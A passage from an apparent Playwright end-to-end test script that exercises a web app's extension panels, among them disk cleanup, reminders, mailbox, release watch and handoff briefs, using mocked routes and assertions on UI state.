  await expect.poll(() => started()).toBe(undefined);
  // A start whose answer was lost is found running, and its end is still announced here.
  f.loseRunReply = true;
  await confirmClean();
  await expect.poll(() => !!started()).toBe(true);
  f.loseRunReply = false;
  await expect(run.getByRole('status')).toHaveText('Running');
  started().finish(4);
  await expect(run.getByRole('status')).toHaveText('Failed: Exit code 4');
  await expect(page.getByText('Exit code 4', { exact: true })).toBeVisible();
  // Terminal panels already open, here and in another window, keep their own tab when the review starts.
  await page.setViewportSize({ width: 2000, height: 1000 }); // room for both side by side
  await page.getByRole('button', { name: 'Open terminal', exact: true }).click();
  const tabs = page.locator('.panel-terminal').getByRole('tab');
  await expect(tabs).toHaveCount(1);
  const mine = await tabs.first().textContent();
  const other = await (await browser.newContext({ viewport: { width: 1440, height: 900 } })).newPage();
  await collectPageErrors(other, errors);
  await other.goto(url);
  await other.getByRole('button', { name: 'Open terminal', exact: true }).click();
  const otherTabs = other.locator('.panel-terminal').getByRole('tab');
  await expect(otherTabs).toHaveCount(1);
  await review.click();
  const reviewing = page.getByRole('region', { name: 'Review cleanup targets' });
  await expect(reviewing.getByTestId('terminal')).toContainText('running disk-cleanup/all');
  await message.click();
  await page.waitForTimeout(2500); // past each Terminal panel's next look at the list
  await expect(message).toBeFocused();
  for (const shown of [tabs, otherTabs]) {
    await expect(shown).toHaveCount(1);
    assert.equal(await shown.first().textContent(), mine);
    await expect(shown.first()).toHaveAttribute('aria-selected', 'true');
  }
  await workShown();
  await page.screenshot({ path: '.cache/extensions-run-review.png' });
  // Only when asked does it show there, and then in one place; a clean end there is a success.
  await reviewing.getByRole('button', { name: 'Open in Terminal' }).click();
  await expect(tabs).toHaveCount(2);
  await expect(page.locator('.panel-terminal').getByRole('tab', { name: 'Review cleanup targets' })).toHaveAttribute('aria-selected', 'true');
  await expect(reviewing.getByTestId('terminal')).toHaveCount(0);
  await expect(otherTabs).toHaveCount(1);
  // Closing that Terminal panel gives the review back to its own panel.
  await page.locator('.dv-tab').filter({ has: page.locator('[data-kind="terminal"]') }).getByRole('button', { name: /^Close/ }).click();
  await expect(reviewing.getByTestId('terminal')).toContainText('running disk-cleanup/all');
  await reviewing.getByRole('button', { name: 'Open in Terminal' }).click();
  await expect(reviewing.getByTestId('terminal')).toHaveCount(0);
  await expect(tabs).toHaveCount(2);
  started().finish(0);
  await expect(reviewing.getByRole('status')).toHaveText('Finished');
  await page.waitForTimeout(1500); // a shell's tab would have closed by now
  await expect(reviewing.getByRole('status')).toHaveText('Finished');
  await reviewing.getByRole('button', { name: 'Show here' }).click();
  await expect(reviewing.getByTestId('terminal')).toContainText('finished with 0');
  await expect(tabs).toHaveCount(1);
  await other.context().close();
  f.runnerSettings.notices = [];
  await drainPageErrors(errors);
  assert.deepEqual(errors, [], 'no page errors in Disk Cleanup');
  await page.close();
  await f.extensions.handle('RemoveExtension', { id: 'disk-cleanup' });
  await f.extensions.handle('RemoveExtension', { id: 'bystander' });
}

let browser;
try {
  browser = await webkit.launch();
  await diskCleanup(browser);
  await scenario(browser, 'dark', true);
  await scenario(browser, 'light', false);
  const page = await browser.newPage();
  const errors = []; await collectPageErrors(page, errors);
  await page.goto(url);
  await page.locator('summary[aria-label="Panels"]').click();
  await page.getByRole('button', { name: 'New Extensions panel', exact: true }).click();
  await page.locator('.extension-home li', { hasText: 'Reminders' }).getByRole('button', { name: 'Install' }).click();
  await page.getByRole('dialog', { name: 'Allow Reminders?' }).getByRole('button', { name: 'Allow and turn on' }).click();
  await page.getByRole('region', { name: 'Reminders details' }).getByRole('button', { name: 'Open Reminders' }).click();
  const reminders = page.frameLocator('iframe.extension-frame').frameLocator('iframe');
  await expect(reminders.getByText('No reminders scheduled.')).toBeVisible();
  const tomorrowMorning = await page.evaluate(() => {
    const date = new Date();
    date.setDate(date.getDate() + 1);
    date.setHours(9, 0, 0, 0);
    return date.toISOString();
  });
  await reminders.getByLabel('Remind me').selectOption('tomorrow');
  await reminders.getByLabel('What should you check?').fill('Morning follow-up');
  await reminders.getByLabel('What should you check?').press('Enter');
  const morning = reminders.getByRole('listitem').filter({ hasText: 'Morning follow-up' });
  await expect(morning.locator('time')).toHaveAttribute('datetime', tomorrowMorning);
  await morning.getByRole('button', { name: 'Cancel' }).click();
  await reminders.getByLabel('Remind me').selectOption('15');
  await reminders.getByLabel('What should you check?').fill('Check the build');
  await reminders.getByRole('button', { name: 'Set reminder' }).click();
  await expect(reminders.locator('#scheduled')).toContainText('Check the build');
  const frame = await inner(page);
  assert.match(await frame.evaluate(() => lazybox.reminders.create('Past', 1).catch(e => e.message)), /future time/);
  await reminders.getByLabel('What should you check?').fill('Cancel this');
  await reminders.getByRole('button', { name: 'Set reminder' }).click();
  const cancelled = reminders.getByRole('listitem').filter({ hasText: 'Cancel this' });
  await cancelled.getByRole('button', { name: 'Cancel' }).click();
  await expect(cancelled).toHaveCount(0);

  const revoked = await frame.evaluate(() => lazybox.reminders.create('Disabled follow-up', Date.now() + 3600000));

  // Set a short deadline through the same SDK used by the panel and leave it.
  await frame.evaluate(() => lazybox.reminders.create('Review results', Date.now() + 1500));
  await page.getByRole('combobox', { name: 'Extension panel' }).selectOption({ label: 'Agent board' });
  const live = page.locator('.account-notice').filter({ hasText: 'Review results' });
  await expect(live).toBeVisible();
  await expect(live.locator('small')).toContainText('Reminders ·');
  await live.getByRole('button', { name: 'Snooze 15 min' }).click();
  await expect(live).toBeHidden();
  await page.goto('about:blank');
  await page.clock.install({ time: new Date(Date.now() + 16 * 60000) });
  await page.goto(url);
  const due = page.locator('.account-notice').filter({ hasText: 'Check the build' });
  await expect(due).toBeVisible();
  await expect(live).toBeVisible();
  await live.getByRole('button', { name: 'Done' }).click();
  await due.getByRole('button', { name: 'Done' }).click();
  await f.extensions.handle('SetExtensionEnabled', { id: 'reminders', enabled: false });
  await page.reload();
  await expect.poll(() => page.evaluate(id => Object.keys(localStorage).some(key => key.endsWith(':' + id)), revoked)).toBe(false);
  await expect(page.locator('.page-layout')).toBeVisible();
  await expect(due).toHaveCount(0);
  await drainPageErrors(errors);assert.deepEqual(errors, [], 'no page errors in the reminders panel');
  async function installPanel(name) {
    await page.getByRole('combobox', { name: 'Extension panel' }).selectOption({ label: 'All extensions…' });
    const row = page.locator('.extension-home li').filter({ has: page.getByText(name, { exact: true }) });
    await row.getByRole('button', { name: 'Install' }).click();
    await page.getByRole('dialog', { name: 'Allow ' + name + '?' }).getByRole('button', { name: 'Allow and turn on' }).click();
    await page.getByRole('region', { name: name + ' details' }).getByRole('button', { name: 'Open ' + name, exact: true }).click();
    return page.frameLocator('iframe.extension-frame').frameLocator('iframe');
  }
  const explain = await installPanel('PR Create / Explain');
  await explain.getByRole('button', {name:'Explain as artifact'}).first().click();
  await expect(explain.locator('#result')).toContainText('Requested in');
  assert.ok(f.mutations.some(m => m.method === 'Apply' && m.body.message?.text.includes('report.v1')));
  const planning = await installPanel('Mission Planning');
  await expect(planning.getByRole('button', {name:'Plan for approval'})).toHaveCount(0);
  f.sessions.find(s => s.id === 'alpha-session').workflow = 'plan';
  await planning.getByRole('button', {name:'Refresh'}).click();
  await planning.getByLabel('Mission outcome').fill('Preserve the draft on reconnect');
  await planning.getByRole('button', {name:'Plan for approval'}).first().click();
  await expect(planning.locator('#result')).toContainText('Requested in');
  assert.ok(f.mutations.some(m => m.method === 'Apply' && m.body.message?.text.includes('Preserve the draft on reconnect')));
  const preview = await installPanel('Preview Desk');
  await expect(preview.getByRole('button', { name: 'Review repository setup' }).first()).toBeVisible();
  await expect(preview.getByRole('listitem').filter({ hasText: 'Setup needs approval' }).first()).toContainText('1 missing file');
  await preview.getByLabel('Ready previews only').check();
  await expect(preview.getByText('No previews are ready.')).toBeVisible();
  await preview.getByLabel('Ready previews only').uncheck();
  const filter = preview.getByRole('searchbox', { name: 'Filter list' });
  await filter.fill('no-matching-service');
  await expect(preview.getByText('No matching items.')).toBeVisible();
  await filter.fill('');
  await expect(preview.getByRole('listitem').first()).toBeVisible();
  const failedService = f.runtimeFor('alpha').actions.find(action => action.member === 'api');
  const previousRun = failedService.runState;
  failedService.runState = { state: 'failed', commandId: 'failed-preview-command' };
  await preview.getByRole('button', { name: 'Refresh' }).click();
  await expect(preview.getByRole('button', { name: 'Inspect failure log' })).toBeVisible();
  failedService.runState = previousRun;
  const manageService = preview.getByRole('button', { name: 'Show in Actions' }).first();
  await expect(manageService).toBeVisible();
  await manageService.click();
  await expect(page.locator('.panel-actions:visible')).toBeVisible();
  await page.locator('.dv-tab').filter({ has: page.locator('[data-kind="extension"]') }).first().click();
  const reads = () => f.extensions.calls.filter(call => call.extension === 'preview-desk' && call.method === 'GetWorkspaceRuntime').length;
  const before = reads();
  await preview.getByRole('button', { name: 'Refresh' }).click();
  await expect.poll(reads).toBeGreaterThan(before);
  const mailbox = await installPanel('Mailbox');
  await mailbox.getByLabel('Repository', {exact:true}).selectOption('acme/web');
  await expect(mailbox.getByRole('listitem')).toHaveCount(1);
  await expect(mailbox.getByRole('listitem')).toContainText('acme/web');
  await mailbox.getByLabel('Repository', {exact:true}).selectOption('');
  await mailbox.getByRole('button', { name: 'Needs you 1' }).click();
  await expect(mailbox.getByRole('listitem')).toHaveCount(1);
  await expect(mailbox.getByRole('searchbox', { name: 'Filter list' })).toBeHidden();
  await expect(mailbox.getByRole('button', { name: 'Open on GitHub: Review the retry policy' })).toBeVisible();
  await expect(mailbox.getByRole('listitem')).toContainText('Review the retry policy');
  await mailbox.getByRole('button', { name: 'All unread 2' }).click();
  await expect(mailbox.getByRole('listitem')).toHaveCount(2);
  // The Runner can return more than a hundred notifications. A direct request
  // beyond that first hundred must still be possible to find and open.
  await page.route('**/ListMailbox', route => route.fulfill({ json: { items: Array.from({ length: 101 }, (_, i) => ({
    id: String(i), repository: 'acme/api', reason: i === 100 ? 'mention' : 'comment',
    title: 'Thread ' + i, url: 'https://github.com/acme/api/issues/' + (i + 1),
  })) } }));
  await mailbox.getByRole('button', { name: 'Refresh' }).click();
  await mailbox.getByRole('button', { name: 'Needs you 1' }).click();
  await expect(mailbox.getByRole('listitem')).toContainText('Thread 100');
  await page.evaluate(() => { window.open = url => { window.__workflowUrl = String(url); return null; }; });
  await mailbox.getByRole('button', { name: 'Open on GitHub' }).click();
  await expect.poll(() => page.evaluate(() => window.__workflowUrl)).toBe('https://github.com/acme/api/issues/101');
  f.tracked.links.push({ collectionId: 'alpha', role: 'delivers', item: {
    kind: 'pull_request', title: 'Two failed checks', ref: { key: 'acme/api#72' }, repository: 'acme/api',
    state: { category: 'open' }, pullRequest: { checks: 'failure', failingChecks: [
      { name: 'Build', url: 'https://github.com/acme/api/actions/runs/72' },
      { name: 'External CI', url: 'https://ci.example.test/72' },
    ] },
  } });
  const releases = await installPanel('Release Watch');
  await expect(releases.getByRole('listitem').first()).toContainText('Production');
  await expect(releases.getByRole('button', { name: 'Review deployment' })).toBeVisible();
  await releases.getByLabel('Release activity filter').selectOption('failures');
  await expect(releases.getByRole('button', {name:'Review deployment'})).toHaveCount(0);
  await releases.getByRole('button', { name: 'Inspect Build' }).click();
  await expect.poll(() => page.evaluate(() => window.__workflowUrl)).toBe('https://github.com/acme/api/actions/runs/72');
  await releases.getByRole('button', { name: 'Inspect External CI' }).click();
  await expect.poll(() => page.evaluate(() => window.__workflowUrl)).toBe('https://github.com/acme/api/pull/72/checks');
  const bootstrap = await installPanel('Workspace Bootstrap');
  await bootstrap.getByLabel('Include idle services').check();
  await expect(bootstrap.getByRole('button', {name:'Open in Actions'}).first()).toBeVisible();
  await bootstrap.getByLabel(/Needs attention only/).check();
  await expect(bootstrap.getByRole('listitem')).toHaveCount(1);
  await expect(bootstrap.getByRole('listitem')).toContainText('1 missing file');
  const apiSetup = f.runtimeFor('alpha').setups.find(setup => setup.member === 'api');
  apiSetup.runState = { state: 'stopped' };
  await bootstrap.getByRole('button', { name: 'Refresh' }).click();
  const interrupted = bootstrap.getByRole('listitem').filter({ hasText: 'api' });
  await expect(interrupted).toContainText('Stopped');
  await expect(interrupted.getByRole('button', { name: 'Inspect stopped setup' })).toBeVisible();
  const radar = await installPanel('Runner Radar');
  await radar.getByLabel('Order').selectOption('newest');
  await radar.getByLabel('Blocked state').selectOption('needs-input');
  await expect(radar.getByRole('button', { name: 'Respond' }).first()).toBeVisible();
  f.artifacts.agentPut({ collectionId: 'alpha', sessionId: 'alpha-session', kind: 'notes', title: 'Handoff checklist', content: 'Verify deployment.' });
  f.tracked.trackingError = 'GitHub connection unavailable';
  const handoff = await installPanel('Handoff Brief');
  const include = handoff.getByRole('button', { name: 'Include Handoff checklist' });
  await expect(include).toHaveAttribute('aria-pressed', 'true');
  await page.route('**/ListArtifacts', route => route.request().headers().authorization?.startsWith('Bearer lbx-ext.')
    ? route.fulfill({ status: 503, json: { code: 'unavailable', message: 'Fixture offline' } }) : route.continue());
  await handoff.getByRole('button', { name: 'Refresh' }).click();
  await expect(handoff.getByText(/Showing the last loaded artifacts/)).toBeVisible();
  await expect(include).toBeVisible();
  await page.unroute('**/ListArtifacts');
  await handoff.getByRole('button', { name: 'Clear selection' }).click();
  await expect(include).toHaveAttribute('aria-pressed', 'false');
  await handoff.getByRole('button', { name: 'Include all sources' }).click();
  await expect(include).toHaveAttribute('aria-pressed', 'true');
  await include.click();
  await expect(include).toHaveAttribute('aria-pressed', 'false');
  await expect(handoff.getByText(/GitHub connection unavailable/)).toBeVisible();
  await handoff.getByLabel('Open decisions').fill('Choose a release window.');
  await handoff.getByLabel('Next step').fill('Verify the deployment.');
  await handoff.getByRole('button', { name: 'Review handoff draft' }).click();
  const draft = page.getByRole('dialog', { name: 'Track as artifact' });
  await expect(draft.getByLabel('Preview')).toContainText('Choose a release window.');
  await expect(draft.getByLabel('Preview')).not.toContainText('Handoff checklist');
  await draft.getByRole('button', { name: 'Track artifact' }).click();
  await expect(draft).toHaveCount(0);
  assert.ok(f.mutations.some(({ method, body }) => method === 'PutArtifact' && body.collectionId === 'alpha' && body.content.includes('Verify the deployment.')));

  await drainPageErrors(errors);
  assert.deepEqual(errors, [], 'workflow panels produced no page errors');
  await page.close();
  console.log('extensions: ok');
} finally {
  await browser?.close();
  await server.close();
  await f.close();
  leak.close(); approved.close();
}
